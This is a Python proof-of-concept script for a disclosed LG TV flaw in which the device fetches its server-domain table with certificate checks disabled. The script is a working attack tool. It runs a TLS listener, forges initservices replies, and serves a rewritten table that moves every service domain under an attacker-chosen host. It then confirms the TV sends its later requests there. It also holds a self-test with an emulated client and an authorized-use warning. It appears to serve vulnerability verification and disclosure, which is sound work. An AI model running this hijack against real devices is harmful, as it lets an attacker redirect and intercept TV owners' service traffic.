#!/usr/bin/env python3
"""
domaintable_tls_probe.py - LGTV-2026-0009: sdx fetches the SDP server-domain
table with certificate verification disabled.

What the device does (all eight TV builds, 3.9.3 through 11.2.0)
----------------------------------------------------------------
sdx::proxy::ServerResponseSettingManager::process_initservices_results reads
initServices.services.serverDomain = {"url": ..., "version": ...} from the
initservices reply. _updateServerDomain fetches `url` when `version` is greater
than the stored table version, on a curl handle whose option function sets
CURLOPT_SSL_VERIFYPEER = 0 and CURLOPT_SSL_VERIFYHOST = 0 with no condition:

    3.9.3 .. 8.3.1    sdx::handler::SDPServerDomainHandle::set_curl_opt
    10.3.1, 11.2.0    sdx::handler::CurlData::set_dwnDomain_opt

It adds `version` to the fetched JSON and installs it with
SDPManager::updateServerDomain. Nothing checks a signature or digest. Every
later SDP request is addressed to the hosts the table names.

What this script does
---------------------
One TLS listener, three certificates chosen by SNI:

  * table host      -> a self-signed certificate whose subject names no host
                       ("verification-must-fail.invalid"). Peer and host
                       verification both fail on it.
  * hijack host     -> the certificate you supply with --hijack-cert/--hijack-key.
                       After the redirect the device verifies the SDP plane
                       against its general trust store, so this must be a
                       publicly trusted certificate for the hijack names.
  * anything else   -> the same unverifiable certificate (the initservices hop
                       in --mode inject).

--mode inject       answers the initservices request with serverDomain.url
                    pointing at the table host, serverDomain.version set to
                    --claimed-version, and an X-Server-Time header. The table
                    reply never carries X-Server-Time.
--mode table-only   answers only the table URL. Use it when LG's own
                    initservices reply raises the version and the table URL's
                    host name resolves to this listener.

The served table is the build's real table (tables/<build>.json: the shipped
/usr/palm/sdx/server_addr_version.conf for 8.3.1 and 11.2.0, the
server list for 10.3.1) under the key that build's setupServerData reads
("v14.0", "10.0.0", "default"), with every `domain` moved under --hijack-host.

Verdict
-------
PASS only when all three happen, in this order:

  1. the table path is requested over the unverifiable certificate;
  2. the first handshake to a hijack name after that is handed the same
     unverifiable certificate (the canary) and the device REJECTS it, which
     shows the ordinary SDP path is verifying at that moment: on 10.3.1 and
     11.2.0 the clock is set (the LGTV-2026-0001 window is closed); on 8.3.1
     the request carries an authorization header;
  3. a later request reaches a hijack name over the trusted certificate.

If the canary is accepted, the verdict is NOT-SEPARATED: the run happened
inside the LGTV-2026-0001 window and does not isolate this defect.

Run only against a device you own or are authorized to test. Python 3.8+,
standard library only; `openssl` generates the unverifiable certificate.
"""

import argparse
import datetime
import json
import secrets
import os
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))

# Per build: table key read by SDPManager::setupServerData and the service
# name field. 11.2.0 looks up the country code first, then "default", then
# "11.0.0" (setupServerData at 0xa2c74).
BUILDS = {
    "8.3.1": {"key": "v14.0", "svc_field": "serviceNames", "lookup": ["v14.0"]},
    "10.3.1": {"key": "10.0.0", "svc_field": "serviceName", "lookup": ["10.0.0"]},
    "11.2.0": {"key": "default", "svc_field": "serviceName",
               "lookup": ["<country>", "default", "11.0.0"]},
}
BAD_CN = "verification-must-fail.invalid"
REJECT_MARKS = ("UNKNOWN_CA", "BAD_CERTIFICATE", "CERTIFICATE_UNKNOWN",
                "CERTIFICATE_EXPIRED", "UNSUPPORTED_CERTIFICATE",
                "DECRYPT_ERROR", "HANDSHAKE_FAILURE", "ACCESS_DENIED")


class State:
    def __init__(self):
        self.lock = threading.Lock()
        self.events = []
        self.table_served_bad_cert = False
        self.table_time = None
        self.canary = "not-yet"          # not-yet | pending | rejected | accepted
        self.hijack_hits = []
        self.initservices_answered = 0
        self.conn_kind = {}              # peer -> "bad" | "trusted" | "canary"
        # verified mode only
        self.time_sent = False           # a trusted hijack reply carried X-Server-Time
        self.canary_time = None          # when the canary was rejected
        self.verified_init_time = None   # initservices answered over the trusted certificate


def now():
    return datetime.datetime.now().isoformat(timespec="milliseconds")


class Probe:
    def __init__(self, a, quiet=False):
        self.a = a
        self.quiet = quiet
        self.st = State()
        self.table_bytes = build_table(a.build, a.hijack_host, a.table)
        self.table_path = a.table_path
        if a.out:
            os.makedirs(a.out, exist_ok=True)

    # ---------------------------------------------------------------- logging
    def log(self, line):
        text = f"{now()}  {line}"
        with self.st.lock:
            self.st.events.append(text)
        if not self.quiet:
            print(text, flush=True)
        if self.a.out:
            with open(os.path.join(self.a.out, "events.log"), "a") as fh:
                fh.write(text + "\n")

    # ------------------------------------------------------------ name tests
    def is_table_name(self, name):
        return bool(name) and name.lower() == self.a.table_host.lower()

    def is_hijack_name(self, name):
        if not name:
            return False
        h = self.a.hijack_host.lower()
        n = name.lower()
        return n == h or n.endswith("." + h)

    # ---------------------------------------------------------------- verdict
    def verdict(self):
        if self.a.mode == "verified":
            return self.verdict_verified()
        s = self.st
        if not s.table_served_bad_cert:
            return "FAIL", "the table path was never requested over the unverifiable certificate"
        if s.canary == "accepted":
            return ("NOT-SEPARATED", "the device accepted the unverifiable certificate on a hijack "
                    "name after the table fetch: its ordinary SDP path was not verifying (clock "
                    "unset, LGTV-2026-0001 window), so this run does not isolate the table fetch")
        if s.canary != "rejected":
            return "FAIL", "no handshake to a hijack name followed the table fetch"
        if not s.hijack_hits:
            return "FAIL", "the canary was rejected but no request reached a hijack name afterwards"
        h = s.hijack_hits[0]
        return ("PASS", f"table fetched over an unverifiable certificate; the device then verified "
                f"(canary rejected) and sent {h['method']} {h['host']}{h['path']} to a host named "
                f"in the served table")

    def verdict_verified(self):
        s = self.st
        if s.canary == "accepted":
            return ("NOT-SEPARATED", "the device accepted the unverifiable certificate on a hijack "
                    "name after the clock was sent: its ordinary SDP path was not verifying")
        if s.canary != "rejected":
            return "FAIL", "no handshake to a hijack name followed the clock-setting reply"
        if s.verified_init_time is None:
            return "FAIL", "no initservices request arrived over the trusted certificate"
        if not s.table_served_bad_cert:
            return "FAIL", "the table path was never requested over the unverifiable certificate"
        if not (s.canary_time < s.table_time and s.verified_init_time < s.table_time):
            return "FAIL", "the table fetch did not follow both the rejected canary and the verified initservices"
        if not s.hijack_hits:
            return "FAIL", "the table was fetched but no request reached a hijack name afterwards"
        h = s.hijack_hits[0]
        return ("PASS", "the device verified its ordinary SDP path (canary rejected), took a new "
                "serverDomain from an initservices reply over a trusted certificate, fetched the "
                f"table over an unverifiable certificate, and then sent {h['method']} "
                f"{h['host']}{h['path']} to a host named in that table")

    def write_result(self):
        v, why = self.verdict()
        res = {"verdict": v, "reason": why, "build": self.a.build, "mode": self.a.mode,
               "table_host": self.a.table_host, "table_path": self.table_path,
               "hijack_host": self.a.hijack_host, "claimed_version": self.a.claimed_version,
               "table_served_bad_cert": self.st.table_served_bad_cert,
               "canary": self.st.canary, "hijack_hits": self.st.hijack_hits[:20],
               "canary_time": self.st.canary_time, "table_time": self.st.table_time,
               "verified_init_time": self.st.verified_init_time,
               "initservices_answered": self.st.initservices_answered}
        if self.a.out:
            with open(os.path.join(self.a.out, "result.json"), "w") as fh:
                json.dump(res, fh, indent=1)
        return res


# ------------------------------------------------------------------ table ---
def rehost(domain, hijack):
    """Keep the labels below the registrable name, move them under `hijack`:
    nextlgsdp.com -> hijack, ibs.nextlgsdp.com -> ibs.hijack,
    ibsstat.tv.wiselg.com -> ibsstat.tv.hijack."""
    labels = domain.split(".")
    sub = labels[:-2]
    return ".".join(sub + [hijack]) if sub else hijack


def build_table(build, hijack, override=None):
    spec = BUILDS[build]
    path = override or os.path.join(HERE, "tables", f"{build}.json")
    with open(path) as fh:
        src = json.load(fh)
    root = src.get("severDomain") or {}
    entries = root.get(spec["key"])
    if entries is None:
        raise SystemExit(f"{path}: no severDomain[{spec['key']!r}] list for build {build}")
    out = []
    for e in entries:
        if spec["svc_field"] not in e:
            raise SystemExit(f"{path}: entry lacks {spec['svc_field']!r} (wrong build?)")
        n = dict(e)
        n["domain"] = rehost(e["domain"], hijack)
        out.append(n)
    # No "version" key: sdx inserts the initservices version itself.
    return json.dumps({"severDomain": {spec["key"]: out}}).encode()


def hostnames(table_bytes, build, country):
    spec = BUILDS[build]
    entries = json.loads(table_bytes)["severDomain"][spec["key"]]
    names = set()
    for e in entries:
        names.add(e["domain"])
        if e.get("domainType") == "default":
            names.add(f"{country}.{e['domain']}")
    return sorted(names)


# ---------------------------------------------------------------- server ----
def make_bad_cert(directory):
    cert = os.path.join(directory, "unverifiable-cert.pem")
    key = os.path.join(directory, "unverifiable-key.pem")
    if not (os.path.exists(cert) and os.path.exists(key)):
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                        "-keyout", key, "-out", cert, "-days", "30",
                        "-subj", f"/CN={BAD_CN}"], check=True, capture_output=True)
    return cert, key


def ctx_for(cert, key):
    c = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    c.load_cert_chain(cert, key)
    return c


class TLSServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def setup_tls(self, probe, bad_ctx, trusted_ctx):
        self.probe = probe
        self.bad_ctx = bad_ctx
        self.trusted_ctx = trusted_ctx
        self.tls_local = threading.local()

        def pick(sslobj, server_name, _ctx):
            p = self.probe
            kind = "bad"
            if p.is_hijack_name(server_name) and self.trusted_ctx is not None:
                with p.st.lock:
                    if p.a.mode == "verified":
                        arm = p.st.time_sent and not p.st.table_served_bad_cert
                    else:
                        arm = p.st.table_served_bad_cert
                    if arm and p.st.canary == "not-yet":
                        p.st.canary = "pending"
                        kind = "canary"
                    elif p.st.canary == "pending":
                        kind = "canary-wait"
                    else:
                        kind = "trusted"
                if kind == "trusted":
                    sslobj.context = self.trusted_ctx
                elif kind == "canary-wait":
                    # A second connection raced the canary: hold it on the
                    # unverifiable certificate too.
                    kind = "canary"
            self.tls_local.kind = kind
            self.tls_local.sni = server_name
            return None

        self.bad_ctx.sni_callback = pick

    def get_request(self):
        sock, addr = self.socket.accept()
        peer = f"{addr[0]}:{addr[1]}"
        p = self.probe
        self.tls_local.kind = "bad"
        self.tls_local.sni = None
        try:
            sock.settimeout(15)
            tls = self.bad_ctx.wrap_socket(sock, server_side=True)
            tls.settimeout(None)
        except (ssl.SSLError, OSError) as e:
            kind, sni = self.tls_local.kind, self.tls_local.sni
            text = str(e).upper()
            rejected = any(m in text for m in REJECT_MARKS)
            if kind == "canary":
                with p.st.lock:
                    if rejected and p.st.canary == "pending":
                        p.st.canary = "rejected"
                        p.st.canary_time = time.time()
                p.log(f"[cany] {'REJECTED' if rejected else 'FAILED  '} peer={peer} sni={sni}  {e}")
            else:
                p.log(f"[tls ] {'REJECTED' if rejected else 'FAILED  '} peer={peer} sni={sni} "
                      f"cert={kind}  {e}")
            sock.close()
            raise OSError("handshake failed")
        kind, sni = self.tls_local.kind, self.tls_local.sni
        if kind == "canary":
            with p.st.lock:
                if p.st.canary == "pending":
                    p.st.canary = "accepted"
            p.log(f"[cany] ACCEPTED peer={peer} sni={sni}  unverifiable certificate taken on a "
                  "hijack name: ordinary path not verifying")
        else:
            p.log(f"[tls ] accepted peer={peer} sni={sni} cert={kind}")
        with p.st.lock:
            p.st.conn_kind[peer] = (kind, sni)
        return tls, addr


class Handler(BaseHTTPRequestHandler):
    server_version = "Apache"
    sys_version = ""

    def log_message(self, fmt, *a):
        pass

    def _send(self, status, data, extra=()):
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        for k, v in extra:
            self.send_header(k, v)
        self.send_header("Connection", "close")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(data)

    def _handle(self):
        p = self.server.probe
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        peer = f"{self.client_address[0]}:{self.client_address[1]}"
        with p.st.lock:
            kind, sni = p.st.conn_kind.get(peer, ("bad", None))
        host = (self.headers.get("Host") or sni or "").split(":")[0]
        path_only = self.path.split("?", 1)[0]

        if p.is_table_name(sni or host) and path_only == p.table_path:
            if kind == "bad":
                with p.st.lock:
                    p.st.table_served_bad_cert = True
                    p.st.table_time = time.time()
            p.log(f"[tabl] {self.command} {host}{self.path} over cert={kind}: served "
                  f"{len(p.table_bytes)}B {p.a.build} table, every domain under {p.a.hijack_host}")
            self._send(200, p.table_bytes)
            return

        if p.a.mode == "verified" and p.is_hijack_name(sni or host) and kind == "trusted":
            ts = [("X-Server-Time", str(int(time.time() * 1000)))]
            if path_only.lower().endswith("/authentication"):
                with p.st.lock:
                    p.st.time_sent = True
                p.log(f"[auth] {self.command} {host}{self.path} over cert=trusted: synthetic token "
                      "with X-Server-Time (sets the clock)")
                self._send(200, auth_body(), extra=ts)
                return
            if "initservices" in path_only.lower():
                url = f"https://{p.a.table_host}{p.table_path}"
                with p.st.lock:
                    p.st.time_sent = True
                    p.st.initservices_answered += 1
                    if p.st.verified_init_time is None:
                        p.st.verified_init_time = time.time()
                p.log(f"[vini] {self.command} {host}{self.path} over cert=trusted: "
                      f"serverDomain.url={url} serverDomain.version={p.a.claimed_version}")
                self._send(200, initservices_body(p.a.initservices_template, url,
                                                  p.a.claimed_version), extra=ts)
                return
            with p.st.lock:
                p.st.time_sent = True
                after = p.st.table_served_bad_cert
                if after:
                    p.st.hijack_hits.append({"method": self.command, "host": host,
                                             "path": self.path, "t": now()})
            p.log(f"[hit ] {self.command} {host}{self.path}  "
                  f"{'request reached a host named in the served table' if after else '(before the table fetch; not counted)'}")
            self._send(200, b"{}", extra=ts)
            return

        if p.is_hijack_name(sni or host) and kind == "trusted":
            with p.st.lock:
                after = p.st.table_served_bad_cert
                if after:
                    p.st.hijack_hits.append({"method": self.command, "host": host,
                                             "path": self.path, "t": now()})
            p.log(f"[hit ] {self.command} {host}{self.path}  "
                  f"{'request reached a host named in the served table' if after else '(before any table fetch; not counted)'}")
            self._send(200, b"{}")
            return

        if p.a.mode == "inject" and "initservices" in path_only.lower():
            url = f"https://{p.a.table_host}{p.table_path}"
            resp = initservices_body(p.a.initservices_template, url, p.a.claimed_version)
            with p.st.lock:
                p.st.initservices_answered += 1
            p.log(f"[init] {self.command} {host}{self.path} over cert={kind}: serverDomain.url={url} "
                  f"serverDomain.version={p.a.claimed_version}")
            self._send(200, resp, extra=[("X-Server-Time", str(int(time.time() * 1000)))])
            return

        if p.a.mode == "inject" and path_only.lower().endswith("/authentication"):
            # sdx authenticates before it sends initservices. The reply carries no
            # X-Server-Time, so the clock stays unset until the initservices reply.
            p.log(f"[auth] {self.command} {host}{self.path} over cert={kind}: synthetic token")
            self._send(200, auth_body())
            return

        p.log(f"[othr] {self.command} {host}{self.path} over cert={kind} ({len(body)}B body)")
        self._send(200, b"{}")

    do_GET = do_POST = do_HEAD = do_PUT = _handle


def auth_body():
    """Top-level "authentication" object that sdx accepts; the duration is in ms."""
    tok = lambda: secrets.token_hex(16)
    return json.dumps({"authentication": {
        "accessToken": tok(), "refreshToken": tok(), "deviceSecret": tok(),
        "deviceUniqueID": tok(), "accessTokenDuration": 86400000}}).encode()


def initservices_body(template, url, version):
    obj = {}
    if template:
        with open(template) as fh:
            obj = json.load(fh)
    ini = obj.setdefault("initServices", {})
    svc = ini.setdefault("services", {})
    svc["serverDomain"] = {"url": url, "version": str(version)}
    return json.dumps(obj).encode()


def serve(probe, bind, port, bad_cert, trusted_cert):
    bad_ctx = ctx_for(*bad_cert)
    trusted_ctx = ctx_for(*trusted_cert) if trusted_cert else None
    srv = TLSServer((bind, port), Handler)
    srv.setup_tls(probe, bad_ctx, trusted_ctx)
    return srv


# ------------------------------------------------------------- self-test ----
# The self-test drives the listener with a client that follows the sdx rules: initservices -> version gate -> table fetch on a
# handle with verification off -> install under the build's key -> later
# requests to the table's hosts with verification on (clock set) or off
# (clock unset). It checks the verdict logic, not the device.

def _openssl(*args):
    subprocess.run(["openssl", *args], check=True, capture_output=True)


def _make_test_ca(d, hijack):
    ca_k, ca_c = os.path.join(d, "ca.key"), os.path.join(d, "ca.pem")
    lk, lc, csr = os.path.join(d, "leaf.key"), os.path.join(d, "leaf.pem"), os.path.join(d, "leaf.csr")
    ext = os.path.join(d, "ext.cnf")
    _openssl("req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", ca_k, "-out", ca_c,
             "-days", "2", "-subj", "/CN=self-test public root",
             "-addext", "basicConstraints=critical,CA:TRUE",
             "-addext", "keyUsage=critical,keyCertSign,cRLSign")
    _openssl("req", "-newkey", "rsa:2048", "-nodes", "-keyout", lk, "-out", csr,
             "-subj", f"/CN={hijack}")
    with open(ext, "w") as fh:
        fh.write(f"subjectAltName=DNS:{hijack},DNS:*.{hijack},DNS:*.tv.{hijack}\n"
                 "basicConstraints=CA:FALSE\nextendedKeyUsage=serverAuth\n"
                 "keyUsage=critical,digitalSignature,keyEncipherment\n"
                 "subjectKeyIdentifier=hash\nauthorityKeyIdentifier=keyid,issuer\n")
    _openssl("x509", "-req", "-in", csr, "-CA", ca_c, "-CAkey", ca_k, "-CAcreateserial",
             "-out", lc, "-days", "2", "-extfile", ext)
    return ca_c, (lc, lk)


def _https(port, sni, method, path, verify_ca=None, body=b""):
    if verify_ca:
        c = ssl.create_default_context(cafile=verify_ca)
    else:
        c = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        c.check_hostname = False
        c.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection(("127.0.0.1", port), timeout=10)
    s = c.wrap_socket(raw, server_hostname=sni)
    req = (f"{method} {path} HTTP/1.1\r\nHost: {sni}\r\nContent-Length: {len(body)}\r\n"
           "Connection: close\r\n\r\n").encode() + body
    s.sendall(req)
    data = b""
    while True:
        chunk = s.recv(65536)
        if not chunk:
            break
        data += chunk
    s.close()
    head, _, payload = data.partition(b"\r\n\r\n")
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        k, _, v = line.decode().partition(":")
        headers[k.strip().lower()] = v.strip()
    return headers, payload


def _emulated_sdx(port, build, ca, verify_table, clock_from_header, country="US"):
    """Returns the host the emulated device ends up dialing, or raises."""
    stored_version = 0.0
    hdr, body = _https(port, f"{country}.nextlgsdp.com", "POST", "/init/10.0.0/initservices",
                       body=b"{}")
    sd = json.loads(body)["initServices"]["services"]["serverDomain"]
    clock_set = clock_from_header and "x-server-time" in hdr
    if float(sd["version"]) <= stored_version:
        raise RuntimeError("version gate not passed")
    url = sd["url"]
    host, _, path = url[len("https://"):].partition("/")
    # Table handle: VERIFYPEER=0/VERIFYHOST=0 on the affected builds.
    _, tbody = _https(port, host, "GET", "/" + path, verify_ca=ca if verify_table else None)
    t = json.loads(tbody)
    t["version"] = sd["version"]                       # what _updateServerDomain adds
    spec = BUILDS[build]
    entries = None
    for k in spec["lookup"]:
        k = country if k == "<country>" else k
        if k in t["severDomain"]:
            entries = t["severDomain"][k]
            break
    if entries is None:
        raise RuntimeError("setupServerData would find no domain key")
    e = entries[0]
    svc = e[spec["svc_field"]]
    target = f"{country}.{e['domain']}" if e["domainType"] == "default" else e["domain"]
    res = (svc if isinstance(svc, str) else svc[0], target, e["baseResource"])
    # Ordinary SDP request: verification follows the clock (10.x/11.x rule).
    try:
        _https(port, target, "POST", "/" + e["baseResource"], verify_ca=ca if clock_set else None)
        first = "accepted"
    except ssl.SSLError:
        first = "rejected"
    if first == "rejected":
        _https(port, target, "POST", "/" + e["baseResource"], verify_ca=ca)
    return res, first


def _emulated_verified(port, ca, verify_table, verify_after_clock, country="US"):
    """Device that already dials the hijack host: auth (clock unset), then
    initservices with verification following the clock, then the table on an
    unverified (affected) or verified (fixed) handle, then an SDP request."""
    h = f"{country}.hijack.test"
    hdr, _ = _https(port, h, "POST", "/auth/10.0.0/authentication")
    clock_set = verify_after_clock and "x-server-time" in hdr
    vca = ca if clock_set else None
    try:
        _https(port, h, "POST", "/init/10.0.0/initservices", verify_ca=vca)
        raise RuntimeError("canary accepted")
    except ssl.SSLError:
        pass
    _, body = _https(port, h, "POST", "/init/10.0.0/initservices", verify_ca=vca)
    sd = json.loads(body)["initServices"]["services"]["serverDomain"]
    host, _, path = sd["url"][len("https://"):].partition("/")
    _https(port, host, "GET", "/" + path, verify_ca=ca if verify_table else None)
    _https(port, h, "GET", "/common/10.0.0/country", verify_ca=vca)


def _run_verified(build, verify_table, verify_after_clock, tmp):
    hijack = "hijack.test"
    ca, leaf = _make_test_ca(tmp, hijack)
    bad = make_bad_cert(tmp)
    a = argparse.Namespace(build=build, mode="verified", hijack_host=hijack,
                           table_host="table.attacker.test", table_path="/domains.json",
                           claimed_version="199999999", table=None, out=None,
                           initservices_template=None, country="US")
    probe = Probe(a, quiet=True)
    srv = serve(probe, "127.0.0.1", 0, bad, leaf)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    err = None
    try:
        _emulated_verified(srv.server_address[1], ca, verify_table, verify_after_clock)
    except Exception as e:                              # noqa: BLE001
        err = e
    time.sleep(0.2)
    srv.shutdown()
    srv.server_close()
    return probe.verdict()[0], err, probe


def _run_case(build, verify_table, clock_header, tmp):
    hijack = "hijack.test"
    ca, leaf = _make_test_ca(tmp, hijack)
    bad = make_bad_cert(tmp)
    a = argparse.Namespace(build=build, mode="inject", hijack_host=hijack,
                           table_host="table.attacker.test", table_path="/domains.json",
                           claimed_version="99999999", table=None, out=None,
                           initservices_template=None, country="US")
    probe = Probe(a, quiet=True)
    srv = serve(probe, "127.0.0.1", 0, bad, leaf)
    port = srv.server_address[1]
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    err = None
    try:
        _emulated_sdx(port, build, ca, verify_table, clock_header)
    except Exception as e:                              # noqa: BLE001
        err = e
    time.sleep(0.2)
    srv.shutdown()
    srv.server_close()
    return probe.verdict()[0], err, probe


def self_test():
    ok = True
    for build in BUILDS:
        t = json.loads(build_table(build, "hijack.test"))
        entries = t["severDomain"][BUILDS[build]["key"]]
        assert entries and all(e["domain"].endswith("hijack.test") for e in entries)
        assert "version" not in t
        cases = [
            ("affected device, clock set", False, True, "PASS"),
            ("table fetch verifies (fixed)", True, True, "FAIL"),
            ("clock unset (LGTV-2026-0001 window)", False, False, "NOT-SEPARATED"),
        ]
        for label, vt, ch, want in cases:
            with tempfile.TemporaryDirectory() as tmp:
                got, err, probe = _run_case(build, vt, ch, tmp)
            good = got == want
            ok &= good
            print(f"self-test {build:7s} {label:38s} -> {got:13s} "
                  f"{'ok' if good else 'MISMATCH (want ' + want + ')'}"
                  + (f"  [client: {type(err).__name__}]" if err else ""))
            if not good:
                for ev in probe.st.events:
                    print("   ", ev)
    for label, vt, vc, want in [
            ("verified mode: affected device", False, True, "PASS"),
            ("verified mode: table fetch verifies (fixed)", True, True, "FAIL"),
            ("verified mode: clock never set", False, False, "NOT-SEPARATED")]:
        with tempfile.TemporaryDirectory() as tmp:
            got, err, probe = _run_verified("10.3.1", vt, vc, tmp)
        good = got == want
        ok &= good
        print(f"self-test 10.3.1  {label:38s} -> {got:13s} "
              f"{'ok' if good else 'MISMATCH (want ' + want + ')'}"
              + (f"  [client: {type(err).__name__}]" if err else ""))
        if not good:
            for ev in probe.st.events:
                print("   ", ev)
    print("self-test: OK" if ok else "self-test: FAILED")
    return 0 if ok else 1


# ------------------------------------------------------------------ main ----
def main():
    ap = argparse.ArgumentParser(
        description="LGTV-2026-0009: serve the SDP server-domain table over a certificate that "
                    "must fail verification, and pass only if the device installs it and then "
                    "sends a verified request to a host the table names.")
    ap.add_argument("--self-test", action="store_true",
                    help="exercise the verdict logic against an emulated client; no device")
    ap.add_argument("--build", choices=sorted(BUILDS), help="device build family (table format)")
    ap.add_argument("--mode", choices=["inject", "table-only", "verified"], default="inject",
                    help="verified: the device already dials --hijack-host for auth and "
                         "initservices (a table installed by an inject run); the probe sets the "
                         "clock over the trusted certificate, checks the canary is rejected, and "
                         "announces a new table from a verified initservices reply")
    ap.add_argument("--hijack-host", help="name the served table moves every SDP domain under")
    ap.add_argument("--hijack-cert", help="publicly trusted certificate (PEM) for the hijack names")
    ap.add_argument("--hijack-key", help="key for --hijack-cert")
    ap.add_argument("--table-host",
                    help="host name of the table URL; inject mode puts it in serverDomain.url, "
                         "table-only mode expects LG's own URL host here")
    ap.add_argument("--table-path", default="/server_domain_list.json",
                    help="path of the table URL (table-only: LG's own path)")
    ap.add_argument("--claimed-version", default="99999999",
                    help="serverDomain.version for inject mode; must exceed the stored version")
    ap.add_argument("--table", help="serve this table file instead of tables/<build>.json")
    ap.add_argument("--initservices-template",
                    help="JSON body to answer initservices with; serverDomain is set inside it")
    ap.add_argument("--country", default="US", help="country prefix for hosts.txt")
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--out", default="domaintable-out")
    a = ap.parse_args()
    if a.self_test:
        return self_test()
    missing = [n for n in ("build", "hijack_host", "hijack_cert", "hijack_key", "table_host")
               if not getattr(a, n)]
    if missing:
        ap.error("required for a device run: " + ", ".join("--" + m.replace("_", "-") for m in missing))
    probe = Probe(a)
    bad = make_bad_cert(a.out)
    with open(os.path.join(a.out, "served-table.json"), "wb") as fh:
        fh.write(probe.table_bytes)
    with open(os.path.join(a.out, "hosts.txt"), "w") as fh:
        fh.write("\n".join(hostnames(probe.table_bytes, a.build, a.country)) + "\n")
    srv = serve(probe, a.bind, a.port, bad, (a.hijack_cert, a.hijack_key))
    probe.log(f"[*] listening {a.bind}:{a.port} build={a.build} mode={a.mode} "
              f"table=https://{a.table_host}{a.table_path} hijack=*.{a.hijack_host}")
    probe.log(f"[*] DNS for {a.table_host} and the names in {a.out}/hosts.txt must resolve here")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        res = probe.write_result()
        probe.log(f"[sum] {res['verdict']}: {res['reason']}")
    return 0 if res["verdict"] == "PASS" else 2


if __name__ == "__main__":
    sys.exit(main())
